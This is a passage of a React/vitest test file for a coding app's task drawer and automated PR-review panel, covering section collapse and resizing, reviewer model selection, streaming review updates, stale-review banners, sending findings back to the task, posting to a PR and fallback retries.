    expect(stored.collapsed?.pr).toBe(true);
    stream1.close();

    // Remount and verify persisted state is restored
    act(() => root?.unmount());
    root = null;

    const stream2 = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream2.response);
    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={task}
        models={SAMPLE_MODELS}
        signalKey="1::0:0:0:0"
        onClose={() => {}}
      />,
    );
    await flush();

    expect(byTestId(container, "right-rail-section-pr").getAttribute("data-collapsed")).toBe("true");
    expect(byTestId(container, "right-rail-section-review").getAttribute("data-collapsed")).toBe("false");
    stream2.close();
  });

  it("supports vertical drag-resizing and keyboard resizing between expanded PR and Review sections with persistence", async () => {
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus());
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot());
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={makeTask({ commits: 2 })}
        models={SAMPLE_MODELS}
        signalKey="2::0:0:0:0"
        onClose={() => {}}
      />,
    );
    await flush();

    const splitter = byTestId(container, "right-rail-splitter-pr-review");
    expect(splitter.getAttribute("role")).toBe("separator");
    expect(splitter.getAttribute("aria-orientation")).toBe("horizontal");
    expect(splitter.getAttribute("aria-valuenow")).toBe("50");

    // Simulate a tall viewport pair (400px + 400px = 800px) so min-heights (210/200px) allow drag & keyboard resizing
    byTestId(container, "right-rail-section-pr").rectHeight = 400;
    byTestId(container, "right-rail-section-review").rectHeight = 400;

    // Drag downward by 120px (out of 800px total pair height -> 65% PR / 35% Review)
    fireReactProp(splitter, "onPointerDown", { pointerId: 1, button: 0, clientY: 300 });
    expect(splitter.getAttribute("data-resizing")).toBe("true");
    fireReactProp(splitter, "onPointerMove", { pointerId: 1, clientY: 420 });
    fireReactProp(splitter, "onPointerUp", { pointerId: 1 });
    await flush();

    expect(splitter.getAttribute("data-resizing")).toBeNull();
    expect(Number(splitter.getAttribute("aria-valuenow"))).toBeGreaterThan(60);
    const storedAfterDrag = JSON.parse(storageMap.get("meridian.rightPanelSections") ?? "{}") as {
      weights?: Record<string, number>;
    };
    expect(storedAfterDrag.weights?.pr).toBeGreaterThan(storedAfterDrag.weights?.review ?? 0);

    // Keyboard ArrowUp shrinks PR and grows Review (and respects section minHeight)
    const beforeKey = Number(splitter.getAttribute("aria-valuenow"));
    fireReactProp(splitter, "onKeyDown", { key: "ArrowUp" });
    await flush();
    expect(Number(splitter.getAttribute("aria-valuenow"))).toBeLessThan(beforeKey);

    // Double-click resets pair back to 50/50
    fireReactProp(splitter, "onDoubleClick", {});
    await flush();
    expect(splitter.getAttribute("aria-valuenow")).toBe("50");
    stream.close();
  });

  it("omits Pull Request and Review sections for Project Chat or Draft tasks (when task is undefined)", async () => {
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus(null));

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="main"
        task={undefined}
        models={SAMPLE_MODELS}
        signalKey="0::0:0:0:0"
        onClose={() => {}}
      />,
    );
    await flush();

    expect(findAll(container, (n) => n.getAttribute("role") === "tab")).toHaveLength(0);
    expect(byTestIdOptional(container, "right-rail-section-pr")).toBeUndefined();
    expect(byTestIdOptional(container, "right-rail-section-review")).toBeUndefined();
    expect(byTestIdOptional(container, "pr-review-pill")).toBeUndefined();
    expect(byTestId(container, "right-rail-section-project").getAttribute("data-collapsed")).toBe("false");
  });

  it("preserves manual reviewer model override, verifyUi toggle, and live stream updates while Review is collapsed", async () => {
    const runningRun = makeRun({
      status: "running",
      verdict: null,
      summary: "",
      findings: [],
      screenshots: [],
      messages: [],
    });
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus());
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ latest: runningRun, history: [runningRun], uiFilesTouched: true }));
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={makeTask({ commits: 2 })}
        models={SAMPLE_MODELS}
        signalKey="2::0:0:0:0"
        onClose={() => {}}
      />,
    );
    await flush();

    // Override model and toggle verifyUi off before collapsing
    setSelectValue(byTestId(container, "review-model-select"), "antigravity:gemini-4-neon-high");
    setCheckbox(byTestId(container, "review-verify-ui-toggle"), false);
    await flush();
    expect(byTestId(container, "pr-review-pill").textContent).toContain("Reviewing · Round 1");

    // Collapse Review section -> TaskReviewPanel stays mounted & hidden, keeping stream live
    click(byTestId(container, "right-rail-toggle-review"));
    await flush();
    expect(byTestId(container, "right-rail-body-review").hasAttribute("hidden")).toBe(true);

    // Live NDJSON completion arrives while Review is collapsed and updates PR pill & Review header badge
    const approvedRun = makeRun({ status: "completed", verdict: "approve", findings: [] });
    await act(async () => {
      stream.push({
        type: "status",
        reviewId: "rev-1",
        status: "completed",
        run: approvedRun,
      });
    });
    await flush();

    expect(byTestId(container, "pr-review-pill").textContent).toContain("Approved · Round 1");
    expect(byTestId(container, "right-rail-toggle-review").textContent).toContain("Approved");

    // Re-expand Review -> manual model override and verifyUi choice are preserved
    click(byTestId(container, "right-rail-toggle-review"));
    await flush();
    expect(byTestId(container, "right-rail-body-review").hasAttribute("hidden")).toBe(false);
    expect(byTestId(container, "review-model-select").value).toBe("antigravity:gemini-4-neon-high");
    expect(byTestId(container, "review-verify-ui-toggle").checked).toBe(false);
    stream.close();
  });
});

/* ------------------------------------------------------------------ */
/*  TaskReviewPanel interaction, streaming, lightbox & handoff tests   */
/* ------------------------------------------------------------------ */

describe("TaskReviewPanel", () => {
  it("pre-selects suggestedModel, allows manual override, auto-checks verifyUi on uiFilesTouched, and starts review", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ uiFilesTouched: true }));
    const startSpy = vi.spyOn(reviewTransport, "startTaskReview").mockResolvedValue({
      ok: true,
      reviewId: "rev-new",
      model: "antigravity:gemini-4-neon-high",
    });
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 2 })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    const modelSelect = byTestId(container, "review-model-select");
    expect(modelSelect.value).toBe("codex:gpt-6.2-sol");
    expect(byTestId(container, "review-author-note").textContent).toContain("Claude · Opus 5.5");

    const verifyToggle = byTestId(container, "review-verify-ui-toggle");
    expect(verifyToggle.checked).toBe(true);

    // Override model and toggle verifyUi off
    setSelectValue(modelSelect, "antigravity:gemini-4-neon-high");
    setCheckbox(verifyToggle, false);
    await flush();

    const runBtn = byTestId(container, "review-run-btn");
    expect(runBtn.textContent).toBe("Run Review");
    expect(runBtn.disabled).toBe(false);
    click(runBtn);
    await flush();

    expect(startSpy).toHaveBeenCalledWith({
      project: "meridian",
      session: "sess-1",
      model: "antigravity:gemini-4-neon-high",
      verifyUi: false,
      effort: "standard",
      lane: "standard",
    });
    stream.close();
  });

  it("initializes Headless/Visible toggle from ReviewSettings.uiVerifyMode, sends displayed mode when verifyUi is checked, disables when unchecked, and sends override in startTaskReview", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue({
      ...DEFAULT_SETTINGS,
      uiVerifyMode: "headless",
    });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ uiFilesTouched: true }));
    const startSpy = vi.spyOn(reviewTransport, "startTaskReview").mockResolvedValue({
      ok: true,
      reviewId: "rev-mode",
      model: "codex:gpt-6.2-sol",
    });
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 2 })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    const verifyToggle = byTestId(container, "review-verify-ui-toggle");
    const headlessBtn = byTestId(container, "review-ui-mode-headless");
    const visibleBtn = byTestId(container, "review-ui-mode-visible");

    expect(verifyToggle.checked).toBe(true);
    expect(headlessBtn.getAttribute("aria-pressed")).toBe("true");
    expect(visibleBtn.getAttribute("aria-pressed")).toBe("false");
    expect(headlessBtn.disabled).toBe(false);
    expect(visibleBtn.disabled).toBe(false);

    // Even without clicking the toggle, starting with verifyUi checked sends the displayed mode
    click(byTestId(container, "review-run-btn"));
    await flush();
    expect(startSpy).toHaveBeenLastCalledWith({
      project: "meridian",
      session: "sess-1",
      model: "codex:gpt-6.2-sol",
      verifyUi: true,
      uiVerifyMode: "headless",
      effort: "standard",
      lane: "standard",
    });

    // Unchecking Verify live UI disables the mode toggle
    setCheckbox(verifyToggle, false);
    await flush();
    expect(headlessBtn.disabled).toBe(true);
    expect(visibleBtn.disabled).toBe(true);

    // Re-checking re-enables it; switching to Visible sends uiVerifyMode: "visible"
    setCheckbox(verifyToggle, true);
    await flush();
    expect(visibleBtn.disabled).toBe(false);
    click(visibleBtn);
    await flush();
    expect(visibleBtn.getAttribute("aria-pressed")).toBe("true");
    expect(headlessBtn.getAttribute("aria-pressed")).toBe("false");

    click(byTestId(container, "review-run-btn"));
    await flush();

    expect(startSpy).toHaveBeenLastCalledWith({
      project: "meridian",
      session: "sess-1",
      model: "codex:gpt-6.2-sol",
      verifyUi: true,
      uiVerifyMode: "visible",
      effort: "standard",
      lane: "standard",
    });
    stream.close();
  });

  it("unchecks verifyUi automatically when no UI files were touched", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ uiFilesTouched: false }));
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 1 })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    expect(byTestId(container, "review-verify-ui-toggle").checked).toBe(false);
    stream.close();
  });

  it("shows a review whose copy changed under it as kept and out of date, saying so once", async () => {
    const sentence = "The task changed while this review ran, so it covers abcdef1, not the latest work.";
    const run = makeRun({ verdict: "approve", findings: [], summary: "All good.", changedDuring: "task" });
    const snapshot = makeSnapshot({ latest: run, history: [run], headSha: "9999999888888888", stale: true });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(snapshot);
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    mount(<TaskReviewPanel project="meridian" session="sess-1" task={makeTask({ commits: 3 })} availableModels={SAMPLE_MODELS} />);
    await flush();

    const banner = byTestId(container, "review-lifecycle-banner");
    expect(banner.getAttribute("data-stage")).toBe("ready_to_rereview");
    expect(banner.getAttribute("data-tone")).toBe("warn");
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Review out of date · Round 1");
    expect(byTestId(container, "review-lifecycle-detail").textContent).toBe(sentence);
    expect(byTestId(container, "review-lifecycle-sha").textContent).toBe("abcdef1 → 9999999");
    // One place: not also a banner, an error box or the body.
    expect((container.textContent ?? "").split(sentence).length - 1).toBe(1);
    for (const id of ["review-dirty-warning", "review-loose-files-note", "review-run-error-box", "review-stream-error"]) {
      expect(byTestIdOptional(container, id)).toBeUndefined();
    }
    // Re-review is the way on; its findings are read, not sent.
    const rerun = byTestId(container, "review-stale-rerun-btn");
    expect(rerun.textContent).toBe("Re-review");
    expect(rerun.disabled).toBe(false);
    expect(byTestIdOptional(container, "review-lifecycle-send-back-btn")).toBeUndefined();
    // The result itself is still there to read.
    expect(container.textContent).toContain("All good.");
    stream.close();
  });

  it("words an unexplained change without a culprit, and never as a review of something else", () => {
    const run = makeRun({ verdict: "approve", findings: [], changedDuring: "files" });
    // Still on the reviewed commit: out of date all the same, and not "compared with something else".
    const state = describeReviewLifecycle(makeSnapshot({ latest: run, history: [run], stale: true }), false);
    expect(state).toMatchObject({
      stage: "ready_to_rereview", title: "Review out of date · Round 1", showRerun: true, rerunLabel: "Re-review",
      showSendBack: false, nextCommitSha: null,
      detail: "The files changed while the review ran, so it covers abcdef1, not what the copy holds now.",
    });
  });

  it("says a failed review's reason once, in the round card", async () => {
    const reason = "Reviewer violated read-only rule and modified worktree files (?? left-by-reviewer.txt).";
    const run = makeRun({ status: "failed", verdict: null, findings: [], summary: "", error: reason, uiVerifyMode: "visible" });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ latest: run, history: [run] }));
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    mount(<TaskReviewPanel project="meridian" session="sess-1" task={makeTask()} availableModels={SAMPLE_MODELS} />);
    await flush();

    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-stage")).toBe("failed");
    expect(byTestId(container, "review-lifecycle-detail").textContent).toBe(reason);
    expect((container.textContent ?? "").split(reason).length - 1).toBe(1);
    expect(byTestIdOptional(container, "review-run-error-box")).toBeUndefined();
    expect(byTestIdOptional(container, "review-dirty-warning")).toBeUndefined();
    stream.close();
  });

  it("puts the reason a re-review is off beside the round card's button, once, and removes it when the turn ends", async () => {
    const reason = "Codex is working. You can review or ship when it finishes.";
    const run = makeRun({ verdict: "approve", findings: [], changedDuring: "task" });
    const snapshot = makeSnapshot({ latest: run, history: [run], headSha: "9999999888888888", stale: true });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(snapshot);
    const working = makeTask({ commits: 3, model: "codex:gpt-6.2-sol", running: true });
    for (const task of [working, { ...working, running: false }]) {
      const stream = createNdjsonStream();
      vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
      mount(<TaskReviewPanel project="meridian" session="sess-1" task={task} availableModels={SAMPLE_MODELS} />);
      await flush();
      const rerun = byTestId(container, "review-stale-rerun-btn");
      expect(rerun.disabled).toBe(task.running);
      expect((container.textContent ?? "").split(reason).length - 1).toBe(task.running ? 1 : 0);
      if (task.running) {
        // Inside the round card, next to the button it explains.
        expect(byTestId(byTestId(container, "review-lifecycle-banner"), "review-disabled-reason").textContent).toBe(reason);
      } else {
        expect(byTestIdOptional(container, "review-disabled-reason")).toBeUndefined();
      }
      stream.close();
      act(() => root?.unmount());
      root = null;
    }
  });

  it("disables Run Review with a brief reason when 0 commits or author turn is running", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot());
    const stream1 = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream1.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 0 })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    expect(byTestId(container, "review-run-btn").disabled).toBe(true);
    expect(byTestId(container, "review-disabled-reason").textContent).toContain("No commits");
    stream1.close();

    act(() => root?.unmount());
    root = null;

    const stream2 = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream2.response);
    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 2, running: true })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    expect(byTestId(container, "review-run-btn").disabled).toBe(true);
    expect(byTestId(container, "review-disabled-reason").textContent).toBe("Claude is working. You can review or ship when it finishes.");
    stream2.close();
  });

  it("streams live NDJSON events (snapshot, message, status, error), supports Stop, and renders verdict/findings/screenshots/lightbox/handoff", async () => {
    const runningRun = makeRun({
      status: "running",
      verdict: null,
      summary: "",
      findings: [],
      screenshots: [],
      messages: [],
    });
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ latest: runningRun, history: [runningRun] }));
    const cancelSpy = vi.spyOn(reviewTransport, "cancelTaskReview").mockResolvedValue({ ok: true });
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    const onSendFindings = vi.fn();

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 2 })}
        availableModels={SAMPLE_MODELS}
        onSendFindings={onSendFindings}
      />,
    );
    await flush();

    // Emit initial snapshot + live tool & assistant messages
    await act(async () => {
      stream.push({ type: "snapshot", snapshot: makeSnapshot({ latest: runningRun, history: [runningRun] }) });
      stream.push({
        type: "message",
        reviewId: "rev-1",
        mode: "replace",
        message: { id: "t1", role: "tool", title: "Read: ProjectChat.tsx", text: "diff", status: "running" },
      });
      stream.push({
        type: "message",
        reviewId: "rev-1",
        mode: "append",
        message: { id: "a1", role: "assistant", text: "Inspecting changes…" },
      });
    });
    await flush();

    expect(byTestId(container, "review-live-stream").textContent).toContain("Inspecting changes…");

    // Stop button calls cancelTaskReview
    click(byTestId(container, "review-stop-btn"));
    await flush();
    expect(cancelSpy).toHaveBeenCalledWith({ project: "meridian", session: "sess-1" });

    // Stream error event renders error banner
    await act(async () => {
      stream.push({ type: "error", reviewId: "rev-1", message: "Transient warning" });
    });
    await flush();
    expect(byTestId(container, "review-stream-error").textContent).toContain("Transient warning");

    // Complete the review with stale flag, dirtyWarning, findings, screenshots, and transcript
    const completedRun = makeRun({
      uiVerifyMode: "headless",
      dirtyWarning: "The task has uncommitted changes (notes.txt). This review covers only abcdef1.",
    });
    const earlierRun = makeRun({
      id: "rev-0",
      commitSha: "1111111222222222",
      verdict: "approve",
      summary: "Looks good on first pass.",
      findings: [],
      screenshots: [],
    });
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({
          latest: completedRun,
          history: [completedRun, earlierRun],
          headSha: "9999999888888888",
          stale: true,
        }),
      });
    });
    await flush();

    // Stale lifecycle banner & the quiet note about the task's loose files
    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-stage")).toBe("ready_to_rereview");
    expect(byTestId(container, "review-lifecycle-title").textContent).toContain("New commits since Round 2");
    expect(byTestId(container, "review-loose-files-note").textContent).toContain("uncommitted changes (notes.txt)");
    expect(byTestIdOptional(container, "review-dirty-warning")).toBeUndefined();

    // Verdict card, findings, UI checks
    expect(byTestId(container, "review-verdict-pill").textContent).toBe("Changes requested");
    expect(byTestId(container, "review-summary").textContent).toContain("Found two issues");
    expect(byTestId(container, "review-ui-checks").textContent).toContain("Live UI verified · Headless");
    expect(byTestId(container, "review-findings").textContent).toContain("apps/ui/src/chat/ProjectChat.tsx:42");

    // Collapsible transcript
    const transcriptToggle = byTestId(container, "review-transcript-toggle");
    expect(transcriptToggle.textContent).toContain("Review transcript (2 items)");
    expect(byTestIdOptional(container, "review-transcript-body")).toBeUndefined();
    click(transcriptToggle);
    await flush();
    expect(byTestId(container, "review-transcript-body")).toBeDefined();

    // Screenshot lightbox open and Escape close
    click(byTestId(container, "review-screenshot-0"));
    await flush();
    const lightbox = findOne(doc.body, (n) => n.getAttribute("role") === "dialog");
    expect(lightbox.getAttribute("aria-label")).toBe("Review tab rendered");
    act(() => {
      doc.dispatchEvent(Object.assign(new Event("keydown", { bubbles: true, cancelable: true }), { key: "Escape" }));
    });
    await flush();
    expect(findOptional(doc.body, (n) => n.getAttribute("role") === "dialog")).toBeUndefined();

    // Send findings to task button formats findings and passes the ID to the composer (only on non-superseded run)
    const sendBackSpy = vi.spyOn(reviewTransport, "markTaskReviewSentBack").mockResolvedValue({
      ok: true,
      run: { ...completedRun, sentBackAt: "2026-12-08T10:08:00Z", sentBackCommit: "abcdef1234567890" },
    });
    // Non-stale snapshot so the active run is not superseded and exposes the send-back button
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({
          latest: completedRun,
          history: [completedRun, earlierRun],
          headSha: completedRun.commitSha,
          stale: false,
        }),
      });
    });
    await flush();
    click(byTestId(container, "review-send-findings-btn"));
    await flush();
    expect(onSendFindings).toHaveBeenCalledTimes(1);
    expect(onSendFindings.mock.calls[0]![0]).toContain("Missing abort cleanup");
    expect(onSendFindings.mock.calls[0]![1]).toBe("rev-1");
    expect(sendBackSpy).not.toHaveBeenCalled();

    // History switcher switches to earlier approved run
    setSelectValue(byTestId(container, "review-history-select"), "rev-0");
    await flush();
    expect(byTestId(container, "review-verdict-pill").textContent).toBe("Approved");
    expect(byTestId(container, "review-summary").textContent).toContain("Looks good on first pass.");
    stream.close();
  });

  it("inserts formatted findings into the task composer and focuses it in ProjectChat", async () => {
    storageMap.set("meridian.taskDetailsOpen", "1");
    storageMap.set("meridian.selectedTask", JSON.stringify({ projectKey: "meridian", sessionId: "sess-1" }));

    const task = makeTask({
      commits: 2,
      latestReview: {
        id: "rev-1",
        commitSha: "abcdef1234567890",
        model: "codex:gpt-6.2-sol",
        status: "completed",
        verdict: "changes_requested",
        findingCount: 2,
        stale: false,
        finishedAt: "2026-12-08T10:07:00Z",
      },
    });
    const chatStream = createNdjsonStream();
    const reviewStream = createNdjsonStream();

    vi.spyOn(chatClient, "listChatSessions").mockResolvedValue([
      makeTask({ id: "main", title: "Project chat", kind: "project-chat", branch: null, folder: null, commits: 0 }),
      task,
    ]);
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus());
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ latest: makeRun(), history: [makeRun()] }));
    const sends: unknown[] = [];
    vi.spyOn(httpTransport, "requestBridge").mockImplementation(async (url, init) => {
      if (url.includes("/projects")) {
        return new Response(JSON.stringify([{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }]), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }
      if (url.includes("/project-chat/review/stream")) {
        return reviewStream.response;
      }
      if (url.includes("/project-chat/send")) {
        sends.push(JSON.parse(String(init?.body)));
        if (sends.length === 1) return Response.json({ ok: false }, { status: 409 });
        return new Response(JSON.stringify({ ok: true }), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }
      return chatStream.response;
    });

    mount(<ProjectChat mode="main" onClose={() => {}} />);
    await flush();

    // Push chat snapshot so Conversation is connected
    await act(async () => {
      chatStream.push({
        type: "snapshot",
        messages: [],
        models: SAMPLE_MODELS,
        model: "claude:claude-opus-5-5",
        turnId: null,
        interrupting: false,
        permission: null,
      });
    });
    await flush();

    // Click advisory review pill on PR tab -> switches to Review tab
    click(byTestId(container, "pr-review-pill"));
    await flush();

    // Click "Send findings to task" -> inserts into composer, does NOT stamp sentBackAt until message is actually sent
    const markSentBackSpy = vi.spyOn(reviewTransport, "markTaskReviewSentBack").mockResolvedValue({
      ok: true,
      run: makeRun({ sentBackAt: "2026-12-08T10:12:00Z", sentBackCommit: "abcdef1234567890" }),
    });
    click(byTestId(container, "review-send-findings-btn"));
    await flush();

    const composer = findOne(container, (n) => n.tagName === "TEXTAREA" && n.getAttribute("aria-label") === "Message");
    expect(composer.value).toContain("Please address the findings from the automated PR review");
    expect(composer.value).toContain("apps/ui/src/chat/ProjectChat.tsx:42");
    expect(composer.focused).toBe(true);
    expect(markSentBackSpy).not.toHaveBeenCalled();

    const text = composer.value;
    const send = () => fireReactProp(composer, "onKeyDown", {
      key: "Enter", shiftKey: false, nativeEvent: { isComposing: false },
    });
    send();
    await flush(3);
    expect(composer.value).toBe(text);
    send();
    await flush(3);
    const body = { project: "meridian", session: "sess-1", reviewId: "rev-1", text, attachments: [] };
    expect(sends).toEqual([body, body]);
    expect(composer.value).toBe("");
    expect(markSentBackSpy).not.toHaveBeenCalled();

    chatStream.close();
    reviewStream.close();
    await flush(2);
  });

  it("supports follow-up steering composer, retry with fallback model, and posting review to an open PR", async () => {
    const stream = createNdjsonStream();
    const completedRun = makeRun({ id: "rev-complete", status: "completed", verdict: "changes_requested" });
    const failedRun = makeRun({
      id: "rev-fail",
      status: "failed",
      verdict: null,
      summary: "",
      findings: [],
      error: "Usage limit reached (429)",
      nextFallbackModel: "antigravity:gemini-4-neon-high",
    });

    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({
        latest: completedRun,
        history: [completedRun, failedRun],
      }),
    );
    const replySpy = vi.spyOn(reviewTransport, "replyTaskReview").mockResolvedValue({ ok: true, reviewId: "rev-complete" });
    const postPrSpy = vi.spyOn(reviewTransport, "postTaskReviewToPr").mockResolvedValue({
      ok: true,
      reviewId: "rev-complete",
      postedAt: "2026-12-08T10:15:00Z",
      postedUrl: "https://github.com/example/meridian/pull/77#issuecomment-123",
    });
    const startSpy = vi.spyOn(reviewTransport, "startTaskReview").mockResolvedValue({
      ok: true,
      reviewId: "rev-retry",
      model: "antigravity:gemini-4-neon-high",
    });
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    const taskWithPr = makeTask({
      pr: { number: 77, url: "https://github.com/example/meridian/pull/77", state: "open" },
    });

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={taskWithPr}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    // 1. Post to PR #77 button is visible and transitions to posted badge
    const postBtn = byTestId(container, "review-post-pr-btn");
    expect(postBtn.textContent).toBe("Post to PR #77");
    click(postBtn);
    await flush();
    expect(postPrSpy).toHaveBeenCalledWith({ project: "meridian", session: "sess-1", reviewId: "rev-complete" });
    expect(byTestIdOptional(container, "review-post-pr-btn")).toBeUndefined();
    const postedBadge = byTestId(container, "review-posted-badge");
    expect(postedBadge.textContent).toBe("Posted to PR #77");
    expect(postedBadge.getAttribute("href")).toBe("https://github.com/example/meridian/pull/77#issuecomment-123");

    // 2. Follow-up steering composer sends reply and clears draft
    const input = byTestId(container, "review-followup-input");
    const sendBtn = byTestId(container, "review-followup-send-btn");
    expect(sendBtn.disabled).toBe(true);
    setTextareaValue(input, "Why do you think the abort cleanup is missing?");
    await flush();
    expect(sendBtn.disabled).toBe(false);
    submitForm(byTestId(container, "review-followup-form"));
    await flush();
    expect(replySpy).toHaveBeenCalledWith({
      project: "meridian",
      session: "sess-1",
      reviewId: "rev-complete",
      text: "Why do you think the abort cleanup is missing?",
    });
    expect(input.value).toBe("");

    // 3. Switching to an earlier failed run hides the fallback retry button
    setSelectValue(byTestId(container, "review-history-select"), "rev-fail");
    await flush();
    expect(byTestIdOptional(container, "review-retry-fallback-btn")).toBeUndefined();

    // 4. When the latest non-stale run fails, Retry with fallback prefers snapshot.nextFallbackModel
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({
          latest: { ...failedRun, id: "rev-fail-latest", nextFallbackModel: "claude:claude-opus-5-5" },
          history: [{ ...failedRun, id: "rev-fail-latest", nextFallbackModel: "claude:claude-opus-5-5" }, completedRun],
          nextFallbackModel: "antigravity:gemini-4-neon-high",
          stale: false,
        }),
      });
    });
    await flush();
    setSelectValue(byTestId(container, "review-history-select"), "rev-fail-latest");
    await flush();
    const retryBtn = byTestId(container, "review-retry-fallback-btn");
    expect(retryBtn.textContent).toContain("Retry with Antigravity · Gemini 4 Neon (High)");
    click(retryBtn);
    await flush();
    expect(startSpy).toHaveBeenCalledWith({
      project: "meridian",
      session: "sess-1",
      model: "antigravity:gemini-4-neon-high",
      verifyUi: true,
      uiVerifyMode: "visible",
      effort: "standard",
      lane: "standard",
    });

    stream.close();
  });

  it("shows Stop and preserves the verdict card when a follow-up runs on an earlier history run", async () => {
    const stream = createNdjsonStream();
    const latestRun = makeRun({ id: "rev-2", status: "completed", verdict: "approve", findings: [] });
    const earlierFollowUp = makeRun({
      id: "rev-1",
      status: "completed",
      followUpRunning: true,
      verdict: "changes_requested",
      summary: "Prior summary still visible during follow-up.",
    });
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({
        latest: latestRun,
        history: [latestRun, earlierFollowUp],
      }),
    );
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ pr: { number: 77, url: "https://github.com/example/meridian/pull/77", state: "open" } })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    // Even while viewing latestRun, Stop is shown (not Re-review) because an earlier run is active
    expect(byTestId(container, "review-stop-btn")).toBeDefined();
    expect(byTestIdOptional(container, "review-run-btn")).toBeUndefined();
    expect(byTestId(container, "review-post-pr-btn").disabled).toBe(true);

    // Switch to the earlier run undergoing follow-up: both live follow-up header and verdict card render
    setSelectValue(byTestId(container, "review-history-select"), "rev-1");
    await flush();
    expect(byTestId(container, "review-live-stream").textContent).toContain("Following up with");
    expect(byTestId(container, "review-verdict-card")).toBeDefined();
    expect(byTestId(container, "review-summary").textContent).toContain("Prior summary still visible");

